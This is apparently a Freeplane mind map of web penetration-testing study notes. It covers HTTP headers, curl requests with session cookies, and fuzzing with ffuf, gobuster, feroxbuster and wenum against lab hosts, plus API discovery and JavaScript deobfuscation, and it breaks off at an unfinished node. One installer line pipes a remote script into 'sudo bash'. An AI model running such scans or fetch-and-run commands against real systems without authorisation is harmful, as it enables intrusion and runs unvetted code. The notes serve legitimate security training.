<map version="freeplane 1.12.15">
<!--To view this file, download free mind mapping software Freeplane from https://www.freeplane.org -->
<bookmarks/>
<node TEXT="Web Penetration Tester" FOLDED="false" ID="ID_696401721" CREATED="1610381621824" MODIFIED="1793517364223" STYLE="oval">
<font SIZE="18"/>
<hook NAME="MapStyle" zoom="0.75131476">
    <properties edgeColorConfiguration="#808080ff,#ff0000ff,#0000ffff,#00ff00ff,#ff00ffff,#00ffffff,#7c0000ff,#00007cff,#007c00ff,#7c007cff,#007c7cff,#7c7c00ff" show_icon_for_attributes="true" auto_compact_layout="true" show_tags="UNDER_NODES" associatedTemplateLocation="template:/standard-1.6.mm" show_note_icons="true" fit_to_viewport="false" show_icons="BESIDE_NODES" showTagCategories="false"/>
    <tags category_separator="::"/>

<map_styles>
<stylenode LOCALIZED_TEXT="styles.root_node" STYLE="oval" UNIFORM_SHAPE="true" VGAP_QUANTITY="24 pt">
<font SIZE="24"/>
<stylenode LOCALIZED_TEXT="styles.predefined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="default" ID="ID_271890427" ICON_SIZE="12 pt" COLOR="#000000" STYLE="fork">
<arrowlink SHAPE="CUBIC_CURVE" COLOR="#000000" WIDTH="2" TRANSPARENCY="200" DASH="" FONT_SIZE="9" FONT_FAMILY="SansSerif" DESTINATION="ID_271890427" STARTARROW="NONE" ENDARROW="DEFAULT"/>
<font NAME="SansSerif" SIZE="10" BOLD="false" ITALIC="false"/>
<richcontent TYPE="DETAILS" CONTENT-TYPE="plain/auto"/>
<richcontent TYPE="NOTE" CONTENT-TYPE="plain/auto"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.details"/>
<stylenode LOCALIZED_TEXT="defaultstyle.tags">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.attributes">
<font SIZE="9"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.note" COLOR="#000000" BACKGROUND_COLOR="#ffffff" TEXT_ALIGN="LEFT"/>
<stylenode LOCALIZED_TEXT="defaultstyle.floating">
<edge STYLE="hide_edge"/>
<cloud COLOR="#f0f0f0" SHAPE="ROUND_RECT"/>
</stylenode>
<stylenode LOCALIZED_TEXT="defaultstyle.selection" BACKGROUND_COLOR="#afd3f7" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#afd3f7"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.user-defined" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="styles.topic" COLOR="#18898b" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subtopic" COLOR="#cc3300" STYLE="fork">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.subsubtopic" COLOR="#669900">
<font NAME="Liberation Sans" SIZE="10" BOLD="true"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.important" ID="ID_67550811">
<icon BUILTIN="yes"/>
<arrowlink COLOR="#003399" TRANSPARENCY="255" DESTINATION="ID_67550811"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.flower" COLOR="#ffffff" BACKGROUND_COLOR="#255aba" STYLE="oval" TEXT_ALIGN="CENTER" BORDER_WIDTH_LIKE_EDGE="false" BORDER_WIDTH="22 pt" BORDER_COLOR_LIKE_EDGE="false" BORDER_COLOR="#f9d71c" BORDER_DASH_LIKE_EDGE="false" BORDER_DASH="CLOSE_DOTS" MAX_WIDTH="6 cm" MIN_WIDTH="3 cm"/>
</stylenode>
<stylenode LOCALIZED_TEXT="styles.AutomaticLayout" POSITION="bottom_or_right" STYLE="bubble">
<stylenode LOCALIZED_TEXT="AutomaticLayout.level.root" COLOR="#000000" STYLE="oval" SHAPE_HORIZONTAL_MARGIN="10 pt" SHAPE_VERTICAL_MARGIN="10 pt">
<font SIZE="18"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,1" COLOR="#0033ff">
<font SIZE="16"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,2" COLOR="#00b439">
<font SIZE="14"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,3" COLOR="#990000">
<font SIZE="12"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,4" COLOR="#111111">
<font SIZE="10"/>
</stylenode>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,5"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,6"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,7"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,8"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,9"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,10"/>
<stylenode LOCALIZED_TEXT="AutomaticLayout.level,11"/>
</stylenode>
</stylenode>
</map_styles>
</hook>
<hook NAME="AutomaticEdgeColor" COUNTER="11" RULE="ON_BRANCH_CREATION"/>
<node TEXT="Web Requests" FOLDED="true" POSITION="bottom_or_right" ID="ID_155081495" CREATED="1793517441838" MODIFIED="1793517458624">
<edge COLOR="#ff0000"/>
<node TEXT="HTTP Headers" ID="ID_562615685" CREATED="1793517481678" MODIFIED="1793517483015">
<node TEXT="General Headers (HTTP requests and responses)" FOLDED="true" ID="ID_201826375" CREATED="1793517492038" MODIFIED="1793518499972">
<node TEXT="Date" ID="ID_324890906" CREATED="1793517503510" MODIFIED="1793517506561">
<node TEXT="date and time at which the message originated, converted to the standard UTC time zone." ID="ID_1384230671" CREATED="1793517507014" MODIFIED="1793517536815"/>
</node>
<node TEXT="Connection" ID="ID_1479730839" CREATED="1793517545022" MODIFIED="1793517549344">
<node TEXT="close" ID="ID_1967812574" CREATED="1793517561357" MODIFIED="1793517564528"/>
<node TEXT="keep-alive" ID="ID_992780669" CREATED="1793517575054" MODIFIED="1793517579760">
<node TEXT="connection remains open to receive more data" ID="ID_779200804" CREATED="1793517581269" MODIFIED="1793517603696"/>
</node>
</node>
<node TEXT="Cache-Control" ID="ID_231197686" CREATED="1793517631870" MODIFIED="1793517633735">
<node TEXT="Controls whether and how the message may be cached by browsers and intermediate proxies.Responses containing sensitive data (session tokens, personal information) should set no-store" ID="ID_1491148761" CREATED="1793517636637" MODIFIED="1793518486678"/>
</node>
</node>
<node TEXT="Entity Headers (common to both the request and response)" FOLDED="true" ID="ID_425188116" CREATED="1793518513563" MODIFIED="1793518651772">
<node TEXT="Content-Type" ID="ID_1167920418" CREATED="1793519711063" MODIFIED="1793519712977">
<node TEXT="media type of the resource being transferred" ID="ID_778067582" CREATED="1793519727519" MODIFIED="1793519728952"/>
</node>
<node TEXT="Content-Length" ID="ID_1991454328" CREATED="1793519740527" MODIFIED="1793519742185"/>
<node TEXT="Content-Encoding" ID="ID_1931226418" CREATED="1793527261504" MODIFIED="1793527261914"/>
<node TEXT="Transfer-Encoding" ID="ID_1222750893" CREATED="1793527286246" MODIFIED="1793527301673"/>
<node TEXT="Boundary" ID="ID_1318099283" CREATED="1793527308166" MODIFIED="1793527310296">
<node TEXT="A parameter of the Content-Type header, used as a marker to separate content when a message contains more than one part, such as a multipart form submission" ID="ID_1284034477" CREATED="1793528813353" MODIFIED="1793528820530"/>
</node>
</node>
</node>
<node TEXT="cURL" ID="ID_576332215" CREATED="1794363028636" MODIFIED="1794363029933">
<node TEXT="-v full details of the HTTP request and response" ID="ID_416809364" CREATED="1794363051486" MODIFIED="1794363054293"/>
<node TEXT="-I send a HEAD request and only display the response headers" ID="ID_1848312718" CREATED="1794363073375" MODIFIED="1794363076153"/>
<node TEXT="-i display both the headers and the response body" ID="ID_907809829" CREATED="1794363093600" MODIFIED="1794363096469"/>
<node TEXT="-A set custom User-Agent" ID="ID_517676134" CREATED="1794363114847" MODIFIED="1794363123512"/>
<node TEXT="-H set the header" ID="ID_264252032" CREATED="1794363350046" MODIFIED="1794363351648">
<node TEXT="curl -H &apos;Authorization: Basic YWRtaW46YWRtaW4=&apos; http://&lt;SERVER_IP&gt;:&lt;PORT&gt;/" ID="ID_1241953299" CREATED="1794363360727" MODIFIED="1794363361933"/>
</node>
<node TEXT="curl -X POST -d &apos;username=admin&amp;password=admin&apos; http://&lt;SERVER_IP&gt;:&lt;PORT&gt;/" ID="ID_575316452" CREATED="1794364488045" MODIFIED="1794364490344"/>
<node TEXT="curl -b &apos;PHPSESSID=c1nsa6op7vtk7kdis7bcnbadf1&apos; http://&lt;SERVER_IP&gt;:&lt;PORT&gt;/" ID="ID_1686685682" CREATED="1794364540558" MODIFIED="1794364542492"/>
<node TEXT="curl -H &apos;Cookie: PHPSESSID=c1nsa6op7vtk7kdis7bcnbadf1&apos; http://&lt;SERVER_IP&gt;:&lt;PORT&gt;/" ID="ID_1985234329" CREATED="1794364708015" MODIFIED="1794364716101"/>
<node TEXT="curl -X POST -d &apos;{&quot;search&quot;:&quot;london&quot;}&apos; -b &apos;PHPSESSID=c1nsa6op7vtk7kdis7bcnbadf1&apos; -H &apos;Content-Type: application/json&apos; http://&lt;SERVER_IP&gt;:&lt;PORT&gt;/search.php&#xa;[&quot;London (UK)&quot;]" ID="ID_1219457894" CREATED="1794365044870" MODIFIED="1794365045675"/>
<node TEXT="curl -X POST -b &apos;PHPSESSID=1dcu07o3hgcm8rht4l1p1le9ts&apos; -d &apos;{&quot;search&quot;:&quot;flag&quot;}&apos; http://154.57.164.67:44711/search.php -H &apos;Content-Type: application/json&apos;" ID="ID_1598275373" CREATED="1794367639079" MODIFIED="1794367639956"/>
</node>
</node>
<node TEXT="WebFuzzing" FOLDED="true" POSITION="bottom_or_right" ID="ID_166045973" CREATED="1793871480320" MODIFIED="1793871487404">
<edge COLOR="#0000ff"/>
<node TEXT="Tooling" ID="ID_532421509" CREATED="1794448631081" MODIFIED="1794448632722">
<node TEXT="sudo apt install -y golang" ID="ID_410087611" CREATED="1794448715065" MODIFIED="1794448717038">
<node TEXT="go version" ID="ID_886975705" CREATED="1794448991441" MODIFIED="1794448992468"/>
</node>
<node TEXT="sudo apt install -y python3 python3-pip" ID="ID_167352339" CREATED="1794448725580" MODIFIED="1794448726977">
<node TEXT="python3 --version" ID="ID_1601768344" CREATED="1794449002678" MODIFIED="1794449003723"/>
</node>
<node TEXT="" ID="ID_763544133" CREATED="1794448753220" MODIFIED="1794448759251">
<hook URI="Screenshot%202026-11-12%20085905.png" SIZE="0.6423983" NAME="ExternalObject"/>
</node>
<node TEXT="FUFF" ID="ID_1494284437" CREATED="1794449022746" MODIFIED="1794449024831">
<node TEXT="go install github.com/ffuf/ffuf/v2@latest" ID="ID_324938241" CREATED="1794449025029" MODIFIED="1794449026059"/>
</node>
<node TEXT="Gobuster" ID="ID_916788490" CREATED="1794449037240" MODIFIED="1794449040239">
<node TEXT="go install github.com/OJ/gobuster/v3@latest" ID="ID_977350590" CREATED="1794449040753" MODIFIED="1794449041718"/>
</node>
<node TEXT="FeroxBuster" ID="ID_467632507" CREATED="1794449096091" MODIFIED="1794449102571">
<node TEXT="curl -sL https://raw.githubusercontent.com/epi052/feroxbuster/main/install-nix.sh | sudo bash -s $HOME/.local/bin" ID="ID_64742495" CREATED="1794449112228" MODIFIED="1794449113665"/>
</node>
<node TEXT="wfuzz/wenum" ID="ID_1803758949" CREATED="1794449182074" MODIFIED="1794449182892"/>
</node>
<node TEXT="Directory and File Fuzzing" ID="ID_1328975134" CREATED="1794449361991" MODIFIED="1794449363539">
<node TEXT="Wordlists" ID="ID_1716683825" CREATED="1794463737078" MODIFIED="1794463741193">
<node TEXT="SecLists" ID="ID_1754679436" CREATED="1794463741897" MODIFIED="1794463742927">
<node TEXT="Discovery/Web-Content/common.txt" ID="ID_1845285456" CREATED="1794463752557" MODIFIED="1794463756179"/>
<node TEXT="Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt" ID="ID_829650989" CREATED="1794463763213" MODIFIED="1794463764162"/>
<node TEXT="Discovery/Web-Content/raft-large-directories.txt" ID="ID_313896119" CREATED="1794463780829" MODIFIED="1794463781383"/>
<node TEXT="Discovery/Web-Content/big.txt" ID="ID_1786332863" CREATED="1794463787792" MODIFIED="1794463788516"/>
</node>
</node>
<node TEXT="Directory Fuzzing" ID="ID_1561285992" CREATED="1794464482980" MODIFIED="1794464484269">
<node TEXT="ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://IP:PORT/FUZZ" ID="ID_907041523" CREATED="1794464492281" MODIFIED="1794464493739"/>
</node>
<node TEXT="File Fuzzing" ID="ID_857821772" CREATED="1794464529811" MODIFIED="1794464530365">
<node TEXT="ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://IP:PORT/w2ksvrus/FUZZ -e .php,.html,.txt,.bak,.js -v" ID="ID_585858201" CREATED="1794464540570" MODIFIED="1794464541672"/>
</node>
</node>
<node TEXT="Recursive Fuzzing" ID="ID_1166599491" CREATED="1794471872048" MODIFIED="1794471873998">
<node TEXT="ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -ic -v -u http://IP:PORT/FUZZ -e .html -recursion" ID="ID_1827989687" CREATED="1794471928284" MODIFIED="1794471929628"/>
<node TEXT="-recursion" ID="ID_753986983" CREATED="1794472255250" MODIFIED="1794472256190"/>
<node TEXT="-ic" ID="ID_1987248793" CREATED="1794472300269" MODIFIED="1794472301258">
<node TEXT="ignores commented lines where wordlists contain comments (lines starting with #)" ID="ID_1458490885" CREATED="1794472314412" MODIFIED="1794472334238"/>
</node>
<node TEXT="-recursion-depth" ID="ID_1522203700" CREATED="1794472642089" MODIFIED="1794472643170"/>
<node TEXT="-date" ID="ID_1330217477" CREATED="1794472655494" MODIFIED="1794472656939">
<node TEXT=" rate at which ffuf sends requests per second, preventing the server from being overloaded" ID="ID_153207713" CREATED="1794472657370" MODIFIED="1794472658301"/>
</node>
<node TEXT="-timeout" ID="ID_956350970" CREATED="1794472668336" MODIFIED="1794472672061"/>
<node TEXT="ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -ic -u http://IP:PORT/FUZZ -e .html -recursion -recursion-depth 2 -rate 500" ID="ID_726502686" CREATED="1794472682853" MODIFIED="1794472683939"/>
<node TEXT="feroxbuster -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -u http://94.237.55.43:40444/recursive_fuzz -x .php,.html -t 200 -C 400,404,401" ID="ID_1930277961" CREATED="1794539714523" MODIFIED="1794539715948"/>
<node TEXT="ffuf -c -ic -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -u &quot;http://154.57.164.83:30351/recursive_fuzz/FUZZ&quot; -recursion -recursion-depth 4" ID="ID_942926290" CREATED="1794547397584" MODIFIED="1794547398277"/>
</node>
<node TEXT="Parameter and Value Fuzzing" ID="ID_618194466" CREATED="1794633897418" MODIFIED="1794633901978">
<node TEXT="wenum/ffuf" ID="ID_178078500" CREATED="1794733757166" MODIFIED="1794794225030">
<node TEXT="install" ID="ID_337531000" CREATED="1794733784943" MODIFIED="1794733787378">
<node TEXT="pipx install git+https://github.com/WebFuzzForge/wenum" ID="ID_532402279" CREATED="1794733798871" MODIFIED="1794733800490"/>
<node TEXT="pipx runpip wenum install setuptools" ID="ID_1562655973" CREATED="1794733805439" MODIFIED="1794733805921"/>
</node>
<node TEXT="wenum -w /usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 -u &quot;http://IP:PORT/get.php?x=FUZZ&quot;" ID="ID_541522487" CREATED="1794738960757" MODIFIED="1794738962369"/>
<node TEXT="ffuf -u http://IP:PORT/post.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -d &quot;y=FUZZ&quot; -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200 -v" ID="ID_1159538466" CREATED="1794794209071" MODIFIED="1794794210378"/>
<node TEXT="ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -mc 200 -u &quot;http://154.57.164.70:32026/get.php?x=FUZZ&quot; -v" ID="ID_425558171" CREATED="1794794980698" MODIFIED="1794794982178"/>
</node>
</node>
<node TEXT="Virtual Host and Subdomain Fuzzing" ID="ID_890768048" CREATED="1794796134881" MODIFIED="1794796136765">
<node TEXT="gobuster" ID="ID_1818783" CREATED="1794796711957" MODIFIED="1794796714745">
<node TEXT="Virtual Host" ID="ID_775104153" CREATED="1794796826306" MODIFIED="1794796831721">
<node TEXT="gobuster vhost -u http://inlanefreight.htb:81 -w /usr/share/seclists/Discovery/Web-Content/common.txt --append-domain" ID="ID_812340491" CREATED="1794796832245" MODIFIED="1794796833339"/>
</node>
<node TEXT="Subdomain" ID="ID_1972478726" CREATED="1794796887624" MODIFIED="1794796893502">
<node TEXT="gobuster dns -d inlanefreight.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt" ID="ID_157129720" CREATED="1794796893851" MODIFIED="1794796894944"/>
<node TEXT="Note: In the latest Gobuster release, -d now sets the delay between requests, not the domain. Use --do or --domain to specify the target domain if you are using the latest version." ID="ID_1731037238" CREATED="1794797296734" MODIFIED="1794797297454"/>
</node>
</node>
</node>
<node TEXT="Filtering Fuzzing Output" ID="ID_849918573" CREATED="1794798052478" MODIFIED="1794798053819">
<node TEXT="Gobuster" ID="ID_797066839" CREATED="1794798085143" MODIFIED="1794798086038">
<node TEXT="only available in the dir fuzzing mode" ID="ID_1480266835" CREATED="1794798115653" MODIFIED="1794798116835">
<node TEXT="-s (include)&#x9;Include only responses with the specified status codes (comma-separated)." ID="ID_1647567727" CREATED="1794798230099" MODIFIED="1794798231596"/>
<node TEXT="-b (exclude)&#x9;Exclude responses with the specified status codes (comma-separated)." ID="ID_1706529469" CREATED="1794798242222" MODIFIED="1794798259566"/>
</node>
<node TEXT="--exclude-length&#x9;Exclude responses with specific content lengths (comma-separated, supports ranges)." ID="ID_1444219863" CREATED="1794798270368" MODIFIED="1794798271575"/>
<node TEXT="--exclude-status 403,400" ID="ID_1004845984" CREATED="1794881363138" MODIFIED="1794881364911"/>
<node TEXT="gobuster dir -u http://example.com/ -w wordlist.txt -s 200,301 --exclude-length 0" ID="ID_1491546700" CREATED="1794798307901" MODIFIED="1794798308796"/>
</node>
<node TEXT="FFUF" ID="ID_46573040" CREATED="1794798315127" MODIFIED="1794798318583">
<node TEXT="-mc (match code)&#x9;Include only responses that match the specified status codes." ID="ID_629289888" CREATED="1794798336903" MODIFIED="1794798337767"/>
<node TEXT="-fc (filter code)&#x9;Exclude responses that match the specified status codes" ID="ID_1956539650" CREATED="1794798349634" MODIFIED="1794798350352"/>
<node TEXT="-fs (filter size)&#x9;Exclude responses with a specific size or range of sizes" ID="ID_430920881" CREATED="1794798392482" MODIFIED="1794798393413"/>
<node TEXT="-ms (match size)&#x9;Include only responses that match a specific size or range of sizes" ID="ID_614939229" CREATED="1794798413085" MODIFIED="1794798414058"/>
<node TEXT="-fw (filter out number of words in response)" ID="ID_108408501" CREATED="1794798425934" MODIFIED="1794798426940"/>
<node TEXT="-mw (match word count)" ID="ID_304630768" CREATED="1794798439273" MODIFIED="1794798440014"/>
<node TEXT="-fl (filter line)&#x9;Exclude responses with a specific number of lines or range of lines" ID="ID_1153968518" CREATED="1794798449287" MODIFIED="1794798449949"/>
<node TEXT="-ml (match line count)" ID="ID_1377096830" CREATED="1794798459870" MODIFIED="1794798460451"/>
<node TEXT="-mt (match time)&#x9;Include only responses that meet a specific time-to-first-byte (TTFB) condition." ID="ID_743435510" CREATED="1794798466366" MODIFIED="1794798524359"/>
</node>
<node TEXT="wenum" ID="ID_395657578" CREATED="1794798631666" MODIFIED="1794798632531">
<node TEXT="--hc (hide code)&#x9;Exclude responses that match the specified status codes." ID="ID_861453289" CREATED="1794798710917" MODIFIED="1794798711831"/>
<node TEXT="--sc (show code)&#x9;Include only responses that match the specified status codes." ID="ID_1971234924" CREATED="1794798722448" MODIFIED="1794798723273"/>
<node TEXT="--hl (hide length)&#x9;Exclude responses with the specified content length (in lines)." ID="ID_1671518255" CREATED="1794798731768" MODIFIED="1794798732809"/>
<node TEXT="--sl (show length)&#x9;Include only responses with the specified content length (in lines)." ID="ID_1416442534" CREATED="1794798743435" MODIFIED="1794798744078"/>
<node TEXT="--hw (hide word)&#x9;Exclude responses with the specified number of words." ID="ID_1215821946" CREATED="1794798753381" MODIFIED="1794798754146"/>
<node TEXT="--sw (show word)&#x9;Include only responses with the specified number of words." ID="ID_1006417546" CREATED="1794798763022" MODIFIED="1794798763674"/>
<node TEXT="--hs (hide size)&#x9;Exclude responses with the specified response size (in bytes or characters)." ID="ID_1418958359" CREATED="1794798772872" MODIFIED="1794798773650"/>
<node TEXT="--ss (show size)&#x9;Include only responses with the specified response size (in bytes or characters)." ID="ID_377938765" CREATED="1794798790993" MODIFIED="1794798791665"/>
<node TEXT="--hr (hide regex)&#x9;Exclude responses whose body matches the specified regular expression." ID="ID_941312280" CREATED="1794798798277" MODIFIED="1794798798936"/>
<node TEXT="--sr (show regex)&#x9;Include only responses whose body matches the specified regular expression." ID="ID_1420924780" CREATED="1794798806948" MODIFIED="1794798807471"/>
<node TEXT="--filter/--hard-filter&#x9;General-purpose filter to show/hide responses or prevent their post-processing using a regular expression." ID="ID_1341537963" CREATED="1794798814129" MODIFIED="1794798814931">
<node TEXT="eg: --filter &quot;Login&quot; will show only responses containing &quot;Login&quot;, while --hard-filter &quot;Login&quot; will hide them and prevent any plugins from processing them." ID="ID_300923939" CREATED="1794799129925" MODIFIED="1794799134621"/>
</node>
</node>
<node TEXT="Feroxbuster" ID="ID_85797233" CREATED="1794799168107" MODIFIED="1794799170015">
<node TEXT="--dont-scan (Request)&#x9;Exclude specific URLs or patterns from being scanned (even if found in links during recursion)." ID="ID_1725675829" CREATED="1794799191311" MODIFIED="1794799193220"/>
<node TEXT="-S, --filter-size&#x9;Exclude responses based on their size (in bytes). You can specify single sizes or comma-separated ranges." ID="ID_1555737652" CREATED="1794799228952" MODIFIED="1794799229609"/>
<node TEXT="-X, --filter-regex&#x9;Exclude responses whose body or headers match the specified regular expression." ID="ID_913638320" CREATED="1794799240600" MODIFIED="1794799241292"/>
<node TEXT="-W, --filter-words&#x9;Exclude responses with a specific word count or range of word counts." ID="ID_1239961610" CREATED="1794799249390" MODIFIED="1794799249964"/>
<node TEXT="-N, --filter-lines&#x9;Exclude responses with a specific line count or range of line counts." ID="ID_1975590479" CREATED="1794799256583" MODIFIED="1794799257147"/>
<node TEXT="-C, --filter-status&#x9;Exclude responses based on specific HTTP status codes. This operates as a denylist." ID="ID_1585621110" CREATED="1794799274835" MODIFIED="1794799275548"/>
<node TEXT="--filter-similar-to&#x9;Exclude responses that are similar to a given webpage." ID="ID_1347855188" CREATED="1794799282748" MODIFIED="1794799283843"/>
<node TEXT="-s, --status-codes&#x9;Include only responses with the specified status codes. This operates as an allowlist (default: all)." ID="ID_171688678" CREATED="1794799331051" MODIFIED="1794799332016"/>
</node>
</node>
<node TEXT="Web APIs" ID="ID_1416947152" CREATED="1794807379512" MODIFIED="1794807381627">
<node TEXT="Identifying Endpoints" ID="ID_1719190284" CREATED="1794809884836" MODIFIED="1794809891768">
<node TEXT="REST" ID="ID_936550714" CREATED="1794810324017" MODIFIED="1794810327528">
<node TEXT="Parameters" ID="ID_1322110119" CREATED="1794810327663" MODIFIED="1794810330828">
<node TEXT="Query Parameters" ID="ID_1188656128" CREATED="1794810337695" MODIFIED="1794810339416">
<node TEXT="/users?limit=10&amp;sort=name" ID="ID_1885620003" CREATED="1794810350056" MODIFIED="1794810350991"/>
</node>
<node TEXT="Path Parameters" ID="ID_946370608" CREATED="1794810360169" MODIFIED="1794810361059">
<node TEXT="/products/{id}pen_spark" ID="ID_1297542496" CREATED="1794810366801" MODIFIED="1794810367963"/>
</node>
<node TEXT="Request Body Parameters" ID="ID_1787267516" CREATED="1794810377639" MODIFIED="1794810378936">
<node TEXT="{ &quot;name&quot;: &quot;New Product&quot;, &quot;price&quot;: 99.99 }" ID="ID_743285429" CREATED="1794810385458" MODIFIED="1794810386289"/>
</node>
</node>
</node>
<node TEXT="SOAP" ID="ID_1614607297" CREATED="1794810465529" MODIFIED="1794810467572">
<node TEXT="rely on XML-based messages and Web Services Description Language (WSDL) files to define their interfaces and operations" ID="ID_592446560" CREATED="1794810484358" MODIFIED="1794810485347"/>
<node TEXT="typically expose a single endpoint" ID="ID_748082851" CREATED="1794810512724" MODIFIED="1794810513345"/>
<node TEXT="parameters are defined within the body of the SOAP message, an XML document" ID="ID_1529792899" CREATED="1794810533149" MODIFIED="1794810533829"/>
<node TEXT="Discovering SOAP Endpoints and Parameters" ID="ID_1789683790" CREATED="1794810655794" MODIFIED="1794810656722">
<node TEXT="WSDL Analysis" ID="ID_1997711413" CREATED="1794810706503" MODIFIED="1794810708360"/>
<node TEXT=" fuzzing can still be helpful in uncovering hidden or undocumented operations or parameters" ID="ID_1490281579" CREATED="1794810727737" MODIFIED="1794810728894"/>
</node>
</node>
<node TEXT="GraphQL" ID="ID_1064327941" CREATED="1794810740841" MODIFIED="1794810742298">
<node TEXT="GraphQL APIs typically have a single endpoint. This endpoint is usually a URL like /graphql" ID="ID_787949849" CREATED="1794810777198" MODIFIED="1794810779454"/>
<node TEXT="" ID="ID_140716311" CREATED="1794810915353" MODIFIED="1794810925825">
<hook URI="Screenshot%202026-11-16%20133507.png" SIZE="0.48154092" NAME="ExternalObject"/>
<node TEXT="query {&#xa;  user(id: 123) {&#xa;    name&#xa;    email&#xa;    posts(limit: 5) {&#xa;      title&#xa;      body&#xa;    }&#xa;  }&#xa;}" ID="ID_1225003496" CREATED="1794810938884" MODIFIED="1794810940822"/>
</node>
<node TEXT="mutation" ID="ID_1211597520" CREATED="1794811035042" MODIFIED="1794811037364">
<node TEXT="" ID="ID_1170371542" CREATED="1794811048360" MODIFIED="1794811059189">
<hook URI="Screenshot%202026-11-16%20133723.png" SIZE="0.4874086" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="Discovering Queries and Mutations" ID="ID_1837056855" CREATED="1794811099933" MODIFIED="1794811101004">
<node TEXT="Introspection" ID="ID_1089463028" CREATED="1794811114442" MODIFIED="1794811115965"/>
<node TEXT="API Documentation" ID="ID_1822635000" CREATED="1794811117090" MODIFIED="1794811125075"/>
<node TEXT="Network Traffic Analysis:" ID="ID_1034414735" CREATED="1794811125801" MODIFIED="1794811139038"/>
</node>
</node>
</node>
<node TEXT="API Fuzzing" ID="ID_131209697" CREATED="1794811218653" MODIFIED="1794811230658">
<node TEXT="Parameter Fuzzing" ID="ID_1998677770" CREATED="1794811452427" MODIFIED="1794811453669"/>
<node TEXT="Data Format Fuzzing" ID="ID_687802385" CREATED="1794811464870" MODIFIED="1794811465341"/>
<node TEXT="Sequence Fuzzing" ID="ID_296445694" CREATED="1794811473631" MODIFIED="1794811474184"/>
<node TEXT="" ID="ID_1858222946" CREATED="1794812776565" MODIFIED="1794812784572">
<hook URI="Screenshot%202026-11-16%20140609.png" SIZE="0.49140048" NAME="ExternalObject"/>
<node TEXT="python3 api_fuzzer.py http://IP:PORT" ID="ID_1040839242" CREATED="1794812791938" MODIFIED="1794812793536"/>
</node>
</node>
</node>
</node>
<node TEXT="JavaScript Deobfuscation" FOLDED="true" POSITION="bottom_or_right" ID="ID_109750966" CREATED="1794974761831" MODIFIED="1794974780902">
<edge COLOR="#00ff00"/>
<node TEXT="Basics" ID="ID_1614195628" CREATED="1794974801065" MODIFIED="1794974817745">
<node TEXT="Minifying" ID="ID_1451781895" CREATED="1794974817991" MODIFIED="1794974820823">
<node TEXT="https://javascript-minifier.com/" ID="ID_250504687" CREATED="1794974828033" MODIFIED="1794974829334"/>
</node>
<node TEXT="Packing" ID="ID_428920223" CREATED="1794974925710" MODIFIED="1794974928064">
<node TEXT="http://beautifytools.com/javascript-obfuscator.php" ID="ID_1239827881" CREATED="1794974928334" MODIFIED="1794974929135"/>
</node>
</node>
<node TEXT="Advanced" ID="ID_1138243212" CREATED="1794975185252" MODIFIED="1794975185880">
<node TEXT="https://obfuscator.io/" ID="ID_1847002651" CREATED="1794975231020" MODIFIED="1794975232375"/>
<node TEXT="http://www.jsfuck.com/" ID="ID_61151160" CREATED="1794975348011" MODIFIED="1794975348644"/>
<node TEXT="https://utf-8.jp/public/jjencode.html" ID="ID_137797187" CREATED="1794975363385" MODIFIED="1794975363897"/>
<node TEXT="https://utf-8.jp/public/aaencode.html" ID="ID_1557557016" CREATED="1794975370484" MODIFIED="1794975371202"/>
</node>
<node TEXT="Deobfuscation" ID="ID_1125882466" CREATED="1794975397143" MODIFIED="1794975398125">
<node TEXT="Beautify" ID="ID_1400468678" CREATED="1794975721298" MODIFIED="1794975722945">
<node TEXT="Browser Dev Tools" ID="ID_1947344950" CREATED="1794975734632" MODIFIED="1794975736100">
<node TEXT="click on the &apos;{ }&apos; button at the bottom" ID="ID_489640467" CREATED="1794975742661" MODIFIED="1794975743894"/>
</node>
<node TEXT="https://prettier.io/playground/" ID="ID_429716836" CREATED="1794975756619" MODIFIED="1794975757339"/>
<node TEXT="https://beautifier.io/" ID="ID_621044572" CREATED="1794975762909" MODIFIED="1794975763544"/>
</node>
<node TEXT="Deobfuscate" ID="ID_1656150572" CREATED="1794975812093" MODIFIED="1794975813211">
<node TEXT="https://matthewfl.com/unPacker.html" ID="ID_58975996" CREATED="1794975818604" MODIFIED="1794975820065"/>
</node>
</node>
<node TEXT="Decoding" ID="ID_1850272726" CREATED="1795061790216" MODIFIED="1795061792449">
